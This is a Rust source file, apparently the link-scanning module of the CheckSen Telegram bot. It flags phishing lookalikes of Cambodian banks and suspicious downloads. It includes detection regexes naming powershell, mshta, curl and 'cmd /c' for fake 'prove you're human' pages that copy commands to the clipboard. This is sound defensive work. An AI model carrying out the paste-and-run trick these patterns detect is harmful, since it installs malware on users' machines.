use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::ops::Range;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, LazyLock, Mutex, OnceLock};
use std::time::Duration;

use chrono::{DateTime, Utc};
use regex::Regex;
use reqwest::dns::{Addrs, Name, Resolve, Resolving};
use reqwest::header::{ACCEPT, CONTENT_DISPOSITION, CONTENT_ENCODING, CONTENT_TYPE, LOCATION};
use reqwest::{Client, Response, Url, redirect};
use serde_json::Value;
use tokio::sync::OnceCell;
use tokio::time::{Instant, timeout_at};
use url::Host;

use super::abusech::AbuseCh;
use super::file::{self, FileKind, Unread};
use super::page::{self, PageText};
use super::reputation::{SafeBrowsing, Threat};
use super::sites::{self, Kind, Site};
use super::{Check, Signal, Subject, khqr};
use crate::alerts::{self, Problem};

const MAX_REDIRECTS: usize = 5;
const NEW_DOMAIN_DAYS: i64 = 30;
/// Fewer than this is a page that says "Loading".
const READABLE_LETTERS: usize = 20;
const REDIRECT_BUDGET: Duration = Duration::from_secs(3);
const TOTAL_BUDGET: Duration = Duration::from_secs(4);
/// What is left of it to read the page that has arrived by then.
const READING_BUDGET: Duration = Duration::from_millis(500);
const RDAP_BOOTSTRAP: &str = "https://data.iana.org/rdap/dns.json";
const MAX_PAGE_BYTES: usize = 512 * 1024;
const MAX_TITLE_CHARS: usize = 80;
/// Longer addresses are judged but never opened.
const MAX_ADDRESS_BYTES: usize = 8 * 1024;
/// A longer name keeps its start and its end, where the type is.
const MAX_NAME_CHARS: usize = 100;
/// Enough of a file to tell a web page from a program.
const HEAD_BYTES: usize = 1024;
pub const GOVERNMENT: &str = "gov.kh";

struct Brand {
    name: &'static str,
    tokens: &'static [&'static str],
    stems: &'static [&'static str],
    misspelled: &'static [&'static str],
}

const fn brand(
    name: &'static str,
    tokens: &'static [&'static str],
    stems: &'static [&'static str],
    misspelled: &'static [&'static str],
) -> Brand {
    Brand {
        name,
        tokens,
        stems,
        misspelled,
    }
}

const BRANDS: [Brand; 15] = [
    brand(
        "ABA",
        &["aba", "ababank"],
        &["ababank", "abamobile", "advancebank", "advancedbank"],
        &["ababank"],
    ),
    brand(
        "ACLEDA",
        &["acleda", "acledabank"],
        &["acleda"],
        &["acleda"],
    ),
    brand("Wing", &["wing", "wingbank"], &["wingbank"], &["wingbank"]),
    brand("Bakong", &["bakong"], &["bakong"], &[]),
    brand(
        "Canadia",
        &["canadia", "canadiabank"],
        &["canadiabank"],
        &[],
    ),
    brand("Vattanac", &["vattanac"], &["vattanac"], &[]),
    brand(
        "Chip Mong",
        &["chipmongbank"],
        &["chipmongbank", "chipmongcommercial"],
        &[],
    ),
    brand("Sathapana", &["sathapana"], &["sathapana"], &[]),
    brand("Hattha", &["hattha", "hatthabank"], &["hatthabank"], &[]),
    brand("PRASAC", &["prasac"], &["prasac"], &[]),
    // "smart" and "truemoney" alone are left out: smart is a common word, truemoney.com is Thai.
    brand("Smart", &["smartaxiata"], &["smartaxiata"], &[]),
    brand("Cellcard", &["cellcard"], &["cellcard"], &[]),
    brand("Metfone", &["metfone"], &["metfone"], &[]),
    brand("TrueMoney", &[], &["truemoneykh", "truemoneycambodia"], &[]),
    brand("Telegram", &["telegram"], &["telegram"], &[]),
];

/// Brands as people's names spell them in Khmer. ស្ថាបនា alone is an ordinary word.
const KHMER_NAMES: [(&str, &str); 11] = [
    ("ABA", "អេប៊ីអេ"),
    ("ABA", "វឌ្ឍនៈអាស៊ី"),
    ("ACLEDA", "អេស៊ីលីដា"),
    ("Wing", "វីង"),
    ("Bakong", BAKONG),
    ("Canadia", "កាណាឌីយ៉ា"),
    ("Sathapana", "ធនាគារស្ថាបនា"),
    ("PRASAC", "ប្រាសាក់"),
    ("PRASAC", "ខេប៊ីប្រាសាក់"),
    ("Cellcard", "សែលកាត"),
    ("Telegram", "តេឡេក្រាម"),
];

/// Also a temple and a district, so it's the brand only with one of `BAKONG_OFFICE`.
const BAKONG: &str = "បាគង";
const BAKONG_OFFICE: [&str; 3] = ["ធនាគារ", "ជំនួយ", "ផ្លូវការ"];

/// Country endings sold to anyone, where "gov" isn't kept for the government.
const FREELY_SOLD: [&str; 9] = ["cc", "cf", "ga", "gq", "st", "su", "tk", "tv", "ws"];
/// A government's own site under a name that anyone could have bought elsewhere.
const REAL_E_GOV: &str = "e-gov.az";
const GOVERNMENT_SERVICES: [&str; 4] = ["arrival", "evisa", "visa", "immigration"];

const OFFICIAL_TELEGRAM_ACCOUNTS: [&str; 4] = ["telegram", "botfather", "telegramtips", "durov"];
/// CheckSen's own bot and channel.
const OWN_CHANNEL: &str = "checksenalerts";
const OWN_ACCOUNTS: [&str; 2] = ["checksen_bot", OWN_CHANNEL];
/// This bot's name as Telegram gives it, which differs on a test bot.
static OWN_BOT: OnceLock<String> = OnceLock::new();
const SUPPORT_WORDS: [&str; 16] = [
    "support",
    "help",
    "helpdesk",
    "service",
    "care",
    "admin",
    "agent",
    "verify",
    "verification",
    "cs",
    "staff",
    "team",
    "bonus",
    "gift",
    "refund",
    "loan",
];
/// What only an office is called. "Agent" isn't here: people put it next to their own name.
const OFFICE_WORDS: [&str; 31] = [
    "bank",
    "support",
    "help",
    "desk",
    "customer",
    "care",
    "official",
    "security",
    "verify",
    "verification",
    "admin",
    "call",
    "hotline",
    "helpline",
    "loan",
    "refund",
    "bonus",
    "alert",
    "department",
    "dept",
    "staff",
    "ធនាគារ",
    "ផ្លូវការ",
    "អតិថិជន",
    "ជំនួយ",
    "គាំទ្រ",
    "សន្តិសុខ",
    "សុវត្ថិភាព",
    "កម្ចី",
    "បុគ្គលិក",
    "បម្រើ",
];
/// Words an office's name may have, which small shops and workers use too.
const COMMON_OFFICE_WORDS: [&str; 17] = [
    "service",
    "online",
    "center",
    "centre",
    "team",
    "info",
    "bot",
    "kh",
    "cambodia",
    "phnompenh",
    "សេវា",
    "សេវាកម្ម",
    "ផ្នែក",
    "ក្រុមការងារ",
    "មជ្ឈមណ្ឌល",
    "កម្ពុជា",
    "ភ្នំពេញ",
];
const PAGE_BANKING_WORDS: [&str; 9] = [
    "bank",
    "login",
    "log",
    "account",
    "verify",
    "pay",
    "wallet",
    "ធនាគារ",
    "គណនី",
];

static OG_TITLE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<meta[^>]*property=["']og:title["'][^>]*content=["']([^"']*)|<meta[^>]*content=["']([^"']*)["'][^>]*property=["']og:title"#)
        .expect("valid regex")
});
static SITE_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<meta[^>]*property=["']og:site_name["'][^>]*content=["']([^"']*)|<meta[^>]*content=["']([^"']*)["'][^>]*property=["']og:site_name"#)
        .expect("valid regex")
});
static ROBOT_CHECK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\brobot\b|\bhuman\b|captcha|រ៉ូបូត|មនុស្សយន្ត|មនុស្សពិត").expect("valid regex")
});
static PASTE_KEYS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\bwin(?:dows)?(?: key| button)? ?\+ ?r\b.{0,300}(?:ctrl ?\+ ?v\b|\bpaste\b|បិទភ្ជាប់)",
    )
    .expect("valid regex")
});
static COPIES: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)clipboard\.writeText|execCommand").expect("valid regex"));
static COMMAND: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:powershell|pwsh|mshta|osascript|(?P<common>curl|cmd(?:\.exe)? /c))\b")
        .expect("valid regex")
});
static PASSWORD_INPUT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)<input[^>]*type\s*=\s*["']?password"#).expect("valid regex")
});

/// How a shop names a bank that it takes payments with.
static PAYS_WITH: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)pay|khqr|accept|បង់").expect("valid regex"));
static ANY_LOGIN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)\b(?:log|sign|in|on|login|signin|logon|welcome|back|home|page|index|document|loading",
        r"|please|wait|enter|confirm\w*|verif\w*|secur\w*|your|my|the|to|for|and|a|account|user",
        r"|unlock|locked|update|claim|refund|compensation|receive|money|reward|gift|bonus",
        r"|customer|client|identity|details|information|phone|mobile|online|internet|banking|bank",
        r"|logo|icon|image|img|banner|background|app|web|otp|pin|code|number|password|untitled|continue)\b",
        r"|សូម|ដោះសោ|ស្វាគមន៍|ផ្ទៀងផ្ទាត់|បញ្ជាក់|បញ្ចូល|ចូល|គណនី|ធនាគារ|អតិថិជន|លេខកូដ|លេខសម្ងាត់|លេខទូរស័ព្ទ",
        r"|របស់|អ្នក|ទៅ|ក្នុង",
    ))
    .expect("valid regex")
});

const BANKING_WORDS: [&str; 11] = [
    "bank", "bnk", "camb", "khmer", "asia", "online", "app", "pay", "login", "verify", "secure",
];

#[derive(Debug, Clone)]
pub struct LinkInfo {
    pub host: String,
    pub redirected_to: Option<String>,
    pub age_days: Option<i64>,
    pub site: Option<&'static Site>,
    pub title: Option<String>,
    /// Found inside a file rather than sent as a link.
    pub in_file: bool,
    /// Its page was opened, but not read to the end.
    pub unread: bool,
}

#[derive(Debug, Clone, Default, PartialEq)]
struct Page {
    og_title: Option<String>,
    title: Option<String>,
    site_name: Option<String>,
    asks_password: bool,
    /// A PIN, a code or a card number.
    asks_secret: bool,
    /// The bank a login page shows when its title names nobody.
    shows_brand: Option<&'static str>,
    /// Only a script draws it, so nothing of it could be read.
    only_script: bool,
    /// Where it sends the visitor on its own.
    forwards: Option<String>,
    tells_to_paste: bool,
    /// What the link downloads, when it's a program rather than a page.
    program: Option<FileKind>,
    /// Where the page's own link to a program goes.
    offers: Option<page::Offer>,
    /// The site answered with an error, something else than a page, or more than was read.
    unread: bool,
}

/// What opening a link gave.
#[derive(Clone)]
pub struct Visited {
    pub check: Check,
    /// What its page says, when that could be anyone's.
    pub text: Option<PageText>,
    pub program: Option<Program>,
}

/// Where an app or program behind a link is. Without `Debug`, so it can't be logged.
#[derive(Clone)]
pub struct Program {
    pub url: Url,
    /// A link on the page someone asked about, rather than that link itself.
    pub offered: bool,
    /// Its kind, when its name or type shows it.
    pub kind: Option<FileKind>,
}

/// A program behind a link, or why it couldn't be read. Without `Debug` too.
pub struct Download {
    pub name: String,
    pub mime: String,
    pub bytes: Result<Vec<u8>, Unread>,
}

/// Programs people get tricked into downloading; `.com` and `.js` are left out because ordinary paths end in them.
const PROGRAM_EXTENSIONS: &[&str] = &[
    "apk",
    "xapk",
    "apks",
    "exe",
    "scr",
    "msi",
    "bat",
    "cmd",
    "vbs",
    "ps1",
    "hta",
    "jar",
    "dmg",
    "iso",
    "lnk",
    "apkm",
    "msix",
    "appinstaller",
    "vbe",
    "wsf",
    "chm",
    "jnlp",
    "pyzw",
    "vhd",
    "vhdx",
    "rdp",
    "mobileconfig",
];

/// Services that put a page running on someone's own computer online for a while.
const TUNNELS: &[&str] = &[
    "trycloudflare.com",
    "ngrok.io",
    "ngrok.app",
    "ngrok.dev",
    "ngrok-free.app",
    "ngrok-free.dev",
    "loca.lt",
    "serveo.net",
    "lhr.life",
    "localhost.run",
    "devtunnels.ms",
];

/// How a link is opened.
#[derive(Clone, Copy, PartialEq)]
pub enum Visit {
    No,
    /// For a check nobody asked for.
    Quiet,
    /// For someone who asked. Also finds the program a page offers.
    Asked,
    /// Also takes the text of a page that could be anyone's, since it is meant for the model.
    Read,
}

static DOWNLOAD_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)filename\*?\s*=\s*(?:utf-8'[^']*')?"?([^";]+)"#).expect("valid regex")
});

pub struct LinkChecker {
    /// None in an offline checker, so it has nothing to open a connection with.
    outside: Option<Outside>,
}

struct Outside {
    http: Client,
    rdap_servers: OnceCell<HashMap<String, Url>>,
    safe_browsing: Option<SafeBrowsing>,
    abusech: Option<Arc<AbuseCh>>,
}

/// What a link's last page and the outside lookups gave away.
#[derive(Default)]
struct Found {
    age_days: Option<i64>,
    page: Option<(Page, Option<PageText>)>,
    threat: Option<Threat>,
    malware_link: Option<bool>,
}

impl LinkChecker {
    pub fn new() -> reqwest::Result<Self> {
        Self::build(PublicOnly)
    }

    /// Judges a link by its own text alone, and never connects to anything.
    pub fn offline() -> reqwest::Result<Self> {
        Ok(Self { outside: None })
    }

    /// Any resolver but `PublicOnly` could let a link reach a private address.
    #[doc(hidden)]
    pub fn with_resolver_for_tests(resolver: impl Resolve + 'static) -> reqwest::Result<Self> {
        Self::build(resolver)
    }

    fn build(resolver: impl Resolve + 'static) -> reqwest::Result<Self> {
        let http = Client::builder()
            .redirect(redirect::Policy::none())
            .no_proxy()
            .timeout(Duration::from_secs(2))
            .user_agent(concat!("CheckSen/", env!("CARGO_PKG_VERSION")))
            .dns_resolver(Arc::new(resolver))
            .build()?;
        Ok(Self {
            outside: Some(Outside {
                http,
                rdap_servers: OnceCell::new(),
                safe_browsing: None,
                abusech: None,
            }),
        })
    }

    pub fn with_abusech(mut self, abusech: Option<Arc<AbuseCh>>) -> Self {
        if let Some(outside) = &mut self.outside {
            outside.abusech = abusech;
        }
        self
    }

    pub fn with_safe_browsing(mut self, safe_browsing: Option<SafeBrowsing>) -> Self {
        if let Some(outside) = &mut self.outside {
            outside.safe_browsing = safe_browsing;
        }
        self
    }

    pub async fn check(&self, url: Url) -> Check {
        self.open(url, Visit::Quiet).await.check
    }

    /// Opens a link someone sent.
    pub async fn open(&self, url: Url, how: Visit) -> Visited {
        self.check_url(url, how).await
    }

    /// For links found inside files: nothing is opened, so one-time links in private documents aren't used up.
    pub async fn check_without_visiting(&self, url: Url) -> Check {
        self.check_url(url, Visit::No).await.check
    }

    /// Reads a program into memory: at most `most` bytes, all within `budget`, counted in
    /// `received` as they arrive. `None` when there is no program to be had.
    pub async fn download(
        &self,
        program: Program,
        most: usize,
        budget: Duration,
        received: &AtomicU64,
    ) -> Option<Download> {
        let outside = self.outside.as_ref()?;
        outside.download(program.url, most, budget, received).await
    }

    async fn check_url(&self, url: Url, how: Visit) -> Visited {
        let start = Instant::now();
        let visit = how != Visit::No;
        let mut chain = match destination(&url) {
            Some(end) => vec![url, end],
            None => vec![url],
        };
        if visit
            && let Some(outside) = &self.outside
            && let Some(end) = chain.pop()
        {
            chain.extend(outside.follow_redirects(end, start + REDIRECT_BUDGET).await);
        }
        let first = &chain[0];
        let last = &chain[chain.len() - 1];

        let mut signals = Vec::new();
        let named = chain
            .iter()
            .filter_map(Url::domain)
            .flat_map(lookalike_signals);
        for signal in chain.iter().flat_map(url_signals).chain(named) {
            if !signals.contains(&signal) {
                signals.push(signal);
            }
        }

        let final_host = last.host_str().unwrap_or_default();
        let site = sites::identify(final_host);
        let Found {
            age_days,
            page,
            threat,
            malware_link,
        } = match &self.outside {
            Some(outside) => outside.look_up(&chain, site, how, start).await,
            None => Found::default(),
        };
        if malware_link == Some(true) {
            signals.push(Signal::KnownMalwareLink);
        }
        if let Some(threat) = threat {
            signals.push(Signal::KnownBadSite(threat));
        }
        if is_new_domain(age_days) {
            signals.push(Signal::NewDomain);
        }
        let (page, text) = page.unwrap_or_default();
        let forwards = page.forwards.as_deref().and_then(|to| last.join(to).ok());
        let forwards = forwards.map(without_last_dot).filter(|to| to != last);
        if let Some(to) = &forwards {
            let named = to.domain().map(lookalike_signals).unwrap_or_default();
            for signal in url_signals(to).into_iter().chain(named) {
                if !signals.contains(&signal) {
                    signals.push(signal);
                }
            }
        }
        let by_anyone = site.is_none_or(|site| site.kind.titles_by_anyone());
        let program = page
            .program
            .or_else(|| program_in_path(last))
            .filter(|_| site.is_none_or(|site| site.kind.has_public_pages()));
        if let Some(kind) = program {
            signals.push(Signal::DownloadsProgram(kind));
        }
        let offered = page.offers.clone().filter(|_| site.is_none());
        let behind = match offered {
            Some((url, kind)) => Some(Program {
                url,
                offered: true,
                kind,
            }),
            None => program.map(|kind| Program {
                url: last.clone(),
                offered: false,
                kind: Some(kind),
            }),
        }
        .filter(|program| visit && is_downloadable(&program.url) && !chain.iter().any(names_user));
        if by_anyone {
            signals.extend(page_signals(&page, &signals));
        }
        let unread = (page.unread || forwards.is_some()) && by_anyone;
        let title = page
            .og_title
            .or(page.title)
            .or(page.site_name)
            .filter(|title| site.is_none_or(|site| !title.eq_ignore_ascii_case(site.name)));

        let host = first.host_str().unwrap_or_default().to_owned();
        let check = Check {
            subject: Subject::Link(LinkInfo {
                redirected_to: (final_host != host).then(|| final_host.to_owned()),
                host,
                age_days,
                site,
                title,
                in_file: !visit,
                unread,
            }),
            signals,
        };
        Visited {
            check,
            text,
            program: behind,
        }
    }
}

impl Outside {
    async fn look_up(
        &self,
        chain: &[Url],
        site: Option<&'static Site>,
        how: Visit,
        start: Instant,
    ) -> Found {
        let visit = how != Visit::No;
        let last = &chain[chain.len() - 1];
        // Queries in private documents can hold tokens, and lookups work on the host and path.
        let mut sent = chain.to_vec();
        if !visit {
            sent.iter_mut().for_each(strip_private);
        }
        let deadline = start + TOTAL_BUDGET;
        let (age_days, page, threat, malware_link) = tokio::join!(
            async {
                let domain = last.domain()?;
                timeout_at(deadline, self.domain_age_days(domain))
                    .await
                    .ok()
                    .flatten()
            },
            async {
                // Banks, email and login sites are never opened, so one-time links aren't used up.
                if !visit || site.is_some_and(|site| !site.kind.has_public_pages()) {
                    return None;
                }
                let by_anyone = site.is_none_or(|site| site.kind.titles_by_anyone());
                let how = match how {
                    Visit::Read if !by_anyone => Visit::Asked,
                    how => how,
                };
                Some(self.fetch_page(last, how, deadline).await)
            },
            async {
                let safe_browsing = self.safe_browsing.as_ref()?;
                let answer = timeout_at(deadline, safe_browsing.lookup(&sent)).await;
                alerts::tried(Problem::SafeBrowsing, matches!(answer, Ok(Ok(_))));
                match answer {
                    Ok(Ok(threat)) => threat,
                    Ok(Err(error)) => {
                        tracing::warn!(%error, "Safe Browsing lookup failed");
                        None
                    }
                    Err(_) => {
                        tracing::warn!("Safe Browsing lookup timed out");
                        None
                    }
                }
            },
            async {
                // Bank and email links can hold one-time tokens, and these sites don't host malware.
                if site.is_some_and(|site| !site.kind.has_public_pages()) {
                    return None;
                }
                let abusech = self.abusech.as_ref()?;
                let answer = timeout_at(deadline, abusech.known_link(&sent)).await;
                alerts::tried(Problem::UrlHaus, matches!(answer, Ok(Ok(_))));
                match answer {
                    Ok(Ok(listed)) => Some(listed),
                    Ok(Err(error)) => {
                        tracing::warn!(%error, "URLhaus lookup failed");
                        None
                    }
                    Err(_) => {
                        tracing::warn!("URLhaus lookup timed out");
                        None
                    }
                }
            }
        );
        Found {
            age_days,
            page,
            threat,
            malware_link,
        }
    }

    async fn follow_redirects(&self, url: Url, deadline: Instant) -> Vec<Url> {
        let mut chain = vec![url];
        while chain.len() <= MAX_REDIRECTS {
            let current = &chain[chain.len() - 1];
            if !is_fetchable(current) || never_visited(current) {
                break;
            }
            let next = timeout_at(deadline, next_hop(&self.http, current))
                .await
                .ok()
                .flatten();
            match next {
                Some(next) => {
                    let end = destination(&next);
                    chain.push(next);
                    chain.extend(end);
                }
                None => break,
            }
        }
        chain
    }

    async fn fetch_page(
        &self,
        url: &Url,
        how: Visit,
        deadline: Instant,
    ) -> (Page, Option<PageText>) {
        let nothing = Page {
            unread: true,
            ..Page::default()
        };
        if !is_fetchable(url) {
            return (nothing, None);
        }
        let request = self.http.get(url.clone()).header(ACCEPT, "text/html");
        let Ok(Ok(mut response)) = timeout_at(deadline, request.send()).await else {
            return (nothing, None);
        };
        let content_type = content_type(&response);
        let status = response.status();
        let program =
            downloaded(&content_type, &disposition(&response)).filter(|_| status.is_success());
        if program.is_some() {
            let page = Page {
                program,
                ..Page::default()
            };
            return (page, None);
        }
        // Browsers show error pages too, and guess the type when there is none.
        if status.is_redirection() || !(content_type.is_empty() || content_type.contains("html")) {
            return (nothing, None);
        }
        if is_packed(&response) {
            return (nothing, None);
        }
        let mut body = Vec::new();
        let arrived_by = deadline - READING_BUDGET;
        let whole = loop {
            match timeout_at(arrived_by, response.chunk()).await {
                Ok(Ok(Some(chunk))) => body.extend_from_slice(&chunk),
                Ok(Ok(None)) => break true,
                _ => break false,
            }
            if body.len() >= MAX_PAGE_BYTES {
                break false;
            }
        };
        let whole = whole && status.is_success();
        let offers = status.is_success().then(|| url.clone());
        // A hostile page can take long to read, and must not hold up the other chats.
        let kept = Arc::new(Mutex::new(nothing));
        let so_far = kept.clone();
        let page = tokio::task::spawn_blocking(move || {
            let keep = |page: &Page| {
                if let Ok(mut so_far) = so_far.lock() {
                    *so_far = page.clone();
                }
            };
            read_page(body, whole, how, offers, &keep)
        });
        match timeout_at(deadline, page).await {
            Ok(Ok(Some(page))) => page,
            // Out of time, so only what was read first counts.
            _ => (
                kept.lock().map(|kept| kept.clone()).unwrap_or_default(),
                None,
            ),
        }
    }

    async fn download(
        &self,
        mut url: Url,
        most: usize,
        budget: Duration,
        received: &AtomicU64,
    ) -> Option<Download> {
        let deadline = Instant::now() + budget;
        for _ in 0..=MAX_REDIRECTS {
            if !is_downloadable(&url) {
                return None;
            }
            // Longer than the deadline, which ends it, only to replace the client's own timeout.
            let request = self.http.get(url.clone()).timeout(budget * 2);
            let Ok(answered) = timeout_at(deadline, request.send()).await else {
                return Some(Download {
                    name: program_name(&url).unwrap_or_else(|| name_in_path(&url)),
                    mime: String::new(),
                    bytes: Err(Unread::DownloadFailed),
                });
            };
            let response = answered.ok()?;
            if !response.status().is_redirection() {
                return read_program(&url, response, most, deadline, received).await;
            }
            let location = response.headers().get(LOCATION)?.to_str().ok()?;
            url = url.join(location).ok().filter(|to| !is_known(to))?;
        }
        None
    }

    async fn domain_age_days(&self, host: &str) -> Option<i64> {
        let domain = psl::domain_str(host)?;
        let servers = self
            .rdap_servers
            .get_or_try_init(|| self.fetch_rdap_servers())
            .await
            .ok()?;
        let tld = domain.rsplit('.').next()?;
        let url = servers.get(tld)?.join(&format!("domain/{domain}")).ok()?;
        let response = self
            .http
            .get(url)
            .header(ACCEPT, "application/rdap+json")
            .send()
            .await
            .ok()?;
        let registered = registration_date(&response.bytes().await.ok()?)?;
        Some((Utc::now() - registered).num_days())
    }

    async fn fetch_rdap_servers(&self) -> anyhow::Result<HashMap<String, Url>> {
        let response = self.http.get(RDAP_BOOTSTRAP).send().await?;
        let body = response.error_for_status()?.bytes().await?;
        parse_rdap_bootstrap(&body).ok_or_else(|| anyhow::anyhow!("invalid RDAP bootstrap"))
    }
}

/// What a page's bytes say, or `None` when they aren't text the bot can read. `whole` is whether
/// they are all of an ordinary page, and `offers` its address if its links may be followed. The
/// quickest signs come first, and each step is given to `keep`, for when there is no time for all.
fn read_page(
    body: Vec<u8>,
    whole: bool,
    how: Visit,
    offers: Option<Url>,
    keep: &dyn Fn(&Page),
) -> Option<(Page, Option<PageText>)> {
    // UTF-16 is full of null bytes; browsers look past a stray one.
    let nulls = body.iter().filter(|byte| **byte == 0).count();
    if nulls * 10 > body.len() {
        return None;
    }
    let html = String::from_utf8_lossy(&body);
    let (mut page, words) = plain_signs(&html);
    page.unread = true;
    keep(&page);
    if how != Visit::Quiet {
        page.offers = offers.and_then(|url| page::offered_program(&html, url));
        keep(&page);
    }
    page.tells_to_paste = tells_to_paste(&html, &words);
    keep(&page);
    let (text, all) = match how {
        Visit::Read => PageText::read(&html),
        _ => (None, true),
    };
    page.unread = !(whole && all) || page.only_script;
    Some((page, text))
}

async fn read_program(
    url: &Url,
    mut response: Response,
    most: usize,
    deadline: Instant,
    received: &AtomicU64,
) -> Option<Download> {
    if !response.status().is_success() {
        return None;
    }
    let mime = content_type(&response);
    let given = DOWNLOAD_NAME
        .captures(&disposition(&response))
        .map(|captures| file_name(captures[1].trim()))
        .filter(|name| !name.is_empty());
    let name = given
        .or_else(|| program_name(url))
        .unwrap_or_else(|| name_in_path(url));
    let file = |bytes| Download {
        name: name.clone(),
        mime: mime.clone(),
        bytes,
    };
    // Unpacking it here would be one more place for a small body to become a huge one.
    if is_packed(&response) {
        return Some(file(Err(Unread::DownloadFailed)));
    }
    // Room that isn't filled takes no memory, but growing would copy the file again and again.
    let mut bytes = Vec::with_capacity(most);
    loop {
        let chunk = match timeout_at(deadline, response.chunk()).await {
            Ok(Ok(Some(chunk))) => chunk,
            Ok(Ok(None)) => break,
            _ => return Some(file(Err(Unread::DownloadFailed))),
        };
        received.fetch_add(chunk.len() as u64, Ordering::Relaxed);
        if bytes.len() + chunk.len() > most {
            let limit = (most / (1024 * 1024)) as u32;
            return Some(file(Err(Unread::TooBig(limit))));
        }
        let had_head = bytes.len() >= HEAD_BYTES;
        bytes.extend_from_slice(&chunk);
        if !had_head && bytes.len() >= HEAD_BYTES && is_page(&bytes[..HEAD_BYTES]) {
            return None;
        }
    }
    let named = [file::kind_from_name(&name), file::kind_from_mime(&mime)];
    let program = match file::kind_from_bytes(&bytes) {
        Some(FileKind::WebPage) => false,
        Some(kind) if file::is_program(kind) || kind == FileKind::Archive => true,
        None if mime == "text/html" || bytes.is_empty() => false,
        _ => named.into_iter().flatten().any(file::is_program),
    };
    program.then(|| file(Ok(bytes)))
}

fn is_page(head: &[u8]) -> bool {
    file::kind_from_bytes(head) == Some(FileKind::WebPage)
}

fn content_type(response: &Response) -> String {
    let value = response.headers().get(CONTENT_TYPE);
    let value = value
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default();
    let kind = value.split(';').next().unwrap_or_default();
    kind.trim().to_ascii_lowercase()
}

fn disposition(response: &Response) -> String {
    let value = response.headers().get(CONTENT_DISPOSITION);
    value
        .map(|value| String::from_utf8_lossy(value.as_bytes()).into_owned())
        .unwrap_or_default()
}

fn is_packed(response: &Response) -> bool {
    let packings = response.headers().get_all(CONTENT_ENCODING);
    packings
        .iter()
        .any(|value| !value.is_empty() && !value.as_bytes().eq_ignore_ascii_case(b"identity"))
}

fn names_user(url: &Url) -> bool {
    !url.username().is_empty() || url.password().is_some()
}

fn is_downloadable(url: &Url) -> bool {
    is_fetchable(url) && !names_user(url)
}

fn is_known(url: &Url) -> bool {
    url.host_str().and_then(sites::identify).is_some()
}

/// Whether a page's link may be followed to a program: a public address at a site the bot
/// doesn't know.
pub(super) fn is_followable(url: &Url) -> bool {
    is_downloadable(url) && !is_known(url)
}

fn parse_page(html: &str) -> Page {
    let (page, words) = plain_signs(html);
    Page {
        tells_to_paste: tells_to_paste(html, &words),
        ..page
    }
}

/// What a page says it is and whether it asks for a password, and the words it shows.
fn plain_signs(html: &str) -> (Page, String) {
    let capture = |regex: &Regex| {
        regex
            .captures(html)
            .and_then(|captures| captures.iter().skip(1).flatten().next())
            .map(|text| clean_text(text.as_str()))
            .filter(|text| !text.is_empty())
    };
    let (title, words) = page::shown(html);
    let form = page::Form::of(html);
    let asks_password = form.password || PASSWORD_INPUT.is_match(html);
    let letters = words.chars().filter(|c| c.is_alphabetic()).count();
    let page = Page {
        og_title: capture(&OG_TITLE),
        title: title.map(clean_text).filter(|title| !title.is_empty()),
        site_name: capture(&SITE_NAME),
        asks_password,
        asks_secret: form.secret,
        shows_brand: Some(&form)
            .filter(|form| asks_password || form.secret)
            .and_then(|form| shown_brand(title.unwrap_or_default(), &words, form)),
        only_script: form.only_script && letters < READABLE_LETTERS,
        forwards: form.forwards,
        ..Page::default()
    };
    (page, format!("{} {words}", title.unwrap_or_default()))
}

/// The fake "prove you're human" page; tutorials mention the same keys without the robot check.
fn tells_to_paste(html: &str, words: &str) -> bool {
    let words = words.replace("&nbsp;", " ");
    let visible = words.split_whitespace().collect::<Vec<_>>().join(" ");
    ROBOT_CHECK.is_match(&visible) && (PASTE_KEYS.is_match(&visible) || copies_command(html))
}

/// Whether a page puts a command on the clipboard. One regex for all of it takes seconds on a
/// hostile page.
fn copies_command(html: &str) -> bool {
    const NEAR: usize = 2_000;
    let copies: Vec<Range<usize>> = COPIES.find_iter(html).map(|found| found.range()).collect();
    let near = |from: usize, to: usize| {
        to - from <= NEAR || (to - from <= NEAR * 4 && html[from..to].chars().count() <= NEAR)
    };
    COMMAND.captures_iter(html).any(|found| {
        let command = found.get_match().range();
        let after = copies.partition_point(|copy| copy.end <= command.start);
        let before = after.checked_sub(1).map(|at| &copies[at]);
        before.is_some_and(|copy| near(copy.end, command.start))
            || found.name("common").is_none()
                && copies
                    .get(after)
                    .is_some_and(|copy| near(command.end, copy.start))
    })
}

fn clean_text(text: &str) -> String {
    let text = text
        .replace('\0', "\u{fffd}")
        .replace("&amp;", "&")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&nbsp;", " ");
    let joined = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if joined.chars().count() > MAX_TITLE_CHARS {
        joined.chars().take(MAX_TITLE_CHARS).collect::<String>() + "…"
    } else {
        joined
    }
}

/// A saved web page's brand claim and password field, judged the same way as a site's.
pub fn html_signals(html: &str) -> Vec<Signal> {
    page_signals(&parse_page(html), &[])
}

pub(super) fn program_in_path(url: &Url) -> Option<FileKind> {
    file::kind_from_name(&program_name(url)?)
}

/// The file name of the program an address names.
fn program_name(url: &Url) -> Option<String> {
    let program = |name: &str| {
        let extension = name.rsplit_once('.')?.1.to_ascii_lowercase();
        PROGRAM_EXTENSIONS
            .contains(&extension.as_str())
            .then(|| file_name(name))
    };
    let in_path = url
        .path_segments()
        .and_then(|parts| parts.rev().find(|part| !part.is_empty()))
        .and_then(program);
    in_path.or_else(|| {
        url.query_pairs()
            .filter(|(key, _)| {
                matches!(
                    key.to_ascii_lowercase().as_str(),
                    "file" | "filename" | "file_name" | "name" | "download" | "path"
                )
            })
            .find_map(|(_, value)| program(&value))
    })
}

/// The last part of an address, or the site when there is none.
